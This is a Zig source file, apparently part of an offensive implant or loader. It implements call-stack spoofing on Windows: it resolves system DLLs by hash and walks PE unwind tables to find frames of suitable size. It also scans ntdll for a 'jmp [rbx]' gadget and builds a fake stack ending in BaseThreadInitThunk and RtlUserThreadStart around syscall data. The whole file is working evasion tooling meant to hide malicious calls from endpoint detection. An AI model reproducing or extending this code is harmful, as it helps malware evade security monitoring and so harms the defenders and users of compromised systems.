const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../resolver.zig");
const defs = @import("../definitions/definitions.zig");
const UNWIND = @import("../definitions/UNWIND.zig");
const PE = @import("../definitions/PE.zig");
const hashes = @import("../definitions/HASHES.zig");
const dbg = common.dbg;

pub const FrameInfo = extern struct {
    return_address: usize,
    frame_size: usize,
};

pub const MAX_FRAMES = 12;

pub const SpoofData = extern struct {
    fixup: usize = 0,               // 0x00
    original_return_addr: usize = 0, // 0x08
    rbx: usize = 0,                 // 0x10
    rdi: usize = 0,                 // 0x18
    rsi: usize = 0,                 // 0x20
    r12: usize = 0,                 // 0x28
    r13: usize = 0,                 // 0x30
    r14: usize = 0,                 // 0x38
    r15: usize = 0,                 // 0x40
    ssn: usize = 0,                 // 0x48
    target_api: usize = 0,          // 0x50
    syscall_gadget: usize = 0,      // 0x58
    gadget_ret: usize = 0,          // 0x60
    gadget_size: usize = 0,         // 0x68
    num_frames: usize = 0,          // 0x70
    reserved: usize = 0,            // 0x78
    frames: [MAX_FRAMES]FrameInfo = undefined, // 0x80+
};

/// Finds suitable frames and gadget to initialize SpoofData with a deep stack.
pub fn setupSyntheticStack(data: *SpoofData) !void {
    const k32 = hashes.H_KERNEL32;
    const ntdll = hashes.H_NTDLL;
    const advapi = hashes.additiveHash("advapi32.dll");
    const kbase = hashes.additiveHash("kernelbase.dll");

    // 1. Resolve core base entry point addresses
    const pBTIT = resolver.resolveAPI(k32, hashes.H_BASETHREADINITTHUNK) orelse return error.BTITNotFound;
    const pRUTS = resolver.resolveAPI(ntdll, hashes.H_RTLUSERTHREADSTART) orelse return error.RUTSNotFound;

    // 2. Find JMP RBX gadget in Ntdll
    data.gadget_ret = findProxyGadget() orelse return error.GadgetNotFound;
    const gadget_frame = findSuitableFrameEx(ntdll, 0x20, 0x100, 1) orelse return error.FrameCalcError;
    data.gadget_size = gadget_frame.frame_size;

    var current_frame: usize = 0;

    // 3. Add 6-8 random intermediate frames to make it "deep"
    const modules = [_]u32{ k32, ntdll, kbase, advapi };
    
    for (0..6) |i| {
        const mod_hash = modules[i % modules.len];
        if (findSuitableFrameEx(mod_hash, 0x20, 0x80, i + 10)) |frame| {
            data.frames[current_frame] = frame;
            current_frame += 1;
        }
    }

    // 4. Setup BaseThreadInitThunk frame (Standard Windows bottom frame)
    const btit_info = findSuitableFrameEx(k32, 0x20, 0x80, 100) orelse return error.FrameCalcError;
    data.frames[current_frame] = FrameInfo{
        .return_address = @intFromPtr(pBTIT) + 0x14,
        .frame_size = btit_info.frame_size,
    };
    current_frame += 1;

    // 5. Setup RtlUserThreadStart frame (The very bottom frame)
    const ruts_info = findSuitableFrameEx(ntdll, 0x20, 0x80, 101) orelse return error.FrameCalcError;
    data.frames[current_frame] = FrameInfo{
        .return_address = @intFromPtr(pRUTS) + 0x21,
        .frame_size = ruts_info.frame_size,
    };
    current_frame += 1;

    data.num_frames = current_frame;
}

pub fn findSuitableFrame(dll_hash: u32) ?FrameInfo {
    return findSuitableFrameEx(dll_hash, 0x20, 0x200, 0);
}

pub fn findSuitableFrameEx(dll_hash: u32, min_size: usize, max_size: usize, salt: usize) ?FrameInfo {
    const base_ptr = resolver.resolveModule(dll_hash) orelse return null;
    const base = @intFromPtr(base_ptr);
    const dos = @as(*const PE.IMAGE_DOS_HEADER, @ptrFromInt(base));
    const nt = @as(*const PE.IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));

    const exception_dir = nt.OptionalHeader.DataDirectory[3];
    if (exception_dir.VirtualAddress == 0) return null;

    const runtime_funcs = @as([*]const UNWIND.RUNTIME_FUNCTION, @ptrFromInt(base + exception_dir.VirtualAddress));
    const count = exception_dir.Size / @sizeOf(UNWIND.RUNTIME_FUNCTION);

    // Randomize start index using system time and optional salt
    const system_time_ptr = @as(*const [2]u32, @ptrFromInt(0x7FFE0008));
    const start_idx = @as(usize, system_time_ptr[0] ^ @as(u32, @truncate(salt))) % count;

    for (0..count) |i| {
        const idx = (start_idx + i) % count;
        const rf = runtime_funcs[idx];
        const ui_ptr = base + rf.UnwindData;
        const ui = @as(*const UNWIND.UNWIND_INFO, @ptrFromInt(ui_ptr));

        // Proxy frame requirements:
        if (ui.FrameRegOffset == 0 and ui.CountOfCodes > 0) {
            var size: usize = 0;
            const unwind_codes = @as([*]const UNWIND.UNWIND_CODE, @ptrCast(&ui.UnwindCode));
            var j: usize = 0;
            while (j < ui.CountOfCodes) : (j += 1) {
                const code = unwind_codes[j].Code;
                const op = code.UnwindOpAndOpInfo & 0xF;
                switch (op) {
                    UNWIND.UWOP_PUSH_NONVOL => size += 8,
                    UNWIND.UWOP_ALLOC_SMALL => {
                        const info = code.UnwindOpAndOpInfo >> 4;
                        size += (info * 8) + 8;
                    },
                    UNWIND.UWOP_ALLOC_LARGE => {
                        const info = code.UnwindOpAndOpInfo >> 4;
                        if (info == 0) {
                            j += 1;
                            size += @as(usize, unwind_codes[j].FrameOffset) * 8;
                        } else {
                            j += 2;
                            const low = unwind_codes[j - 1].FrameOffset;
                            const high = unwind_codes[j].FrameOffset;
                            size += @as(usize, low) | (@as(usize, high) << 16);
                        }
                    },
                    UNWIND.UWOP_SAVE_NONVOL, UNWIND.UWOP_SAVE_XMM128 => j += 1,
                    UNWIND.UWOP_SAVE_NONVOL_FAR, UNWIND.UWOP_SAVE_XMM128_FAR => j += 2,
                    else => {},
                }
            }

            if (size >= min_size and size <= max_size) {
                return FrameInfo{
                    .return_address = base + rf.BeginAddress + ui.SizeOfProlog,
                    .frame_size = size + 8, 
                };
            }
        }
    }

    return null;
}

/// Finds a 'jmp rbx' or 'call rbx' gadget in a signed DLL
pub fn findProxyGadget() ?usize {
    const ntdll = resolver.resolveModule(hashes.H_NTDLL) orelse return null;
    const base = @intFromPtr(ntdll);
    const dos = @as(*const PE.IMAGE_DOS_HEADER, @ptrFromInt(base));
    const nt = @as(*const PE.IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));

    const text_section = findSection(nt, ".text") orelse return null;
    const start = base + text_section.VirtualAddress;
    const end = start + text_section.Misc.VirtualSize;

    var ptr = start;
    while (ptr < end - 2) : (ptr += 1) {
        const b = @as([*]const u8, @ptrFromInt(ptr));
        // FF 23 = jmp [rbx]
        if (b[0] == 0xFF and b[1] == 0x23) {
            dbg("[StackSpoof] Found jmp [rbx] gadget at 0x{X}", .{ptr});
            return ptr;
        }
    }

    return null;
}

fn findSection(nt: *const PE.IMAGE_NT_HEADERS64, name: []const u8) ?PE.IMAGE_SECTION_HEADER {
    const section_ptr = @intFromPtr(nt) + @sizeOf(PE.IMAGE_NT_HEADERS64);
    const current = @as([*]const PE.IMAGE_SECTION_HEADER, @ptrFromInt(section_ptr));

    for (0..nt.FileHeader.NumberOfSections) |i| {
        const section = current[i];
        var sname: [8]u8 = undefined;
        @memcpy(&sname, &section.Name);
        if (std.mem.startsWith(u8, &sname, name)) return section;
    }
    return null;
}
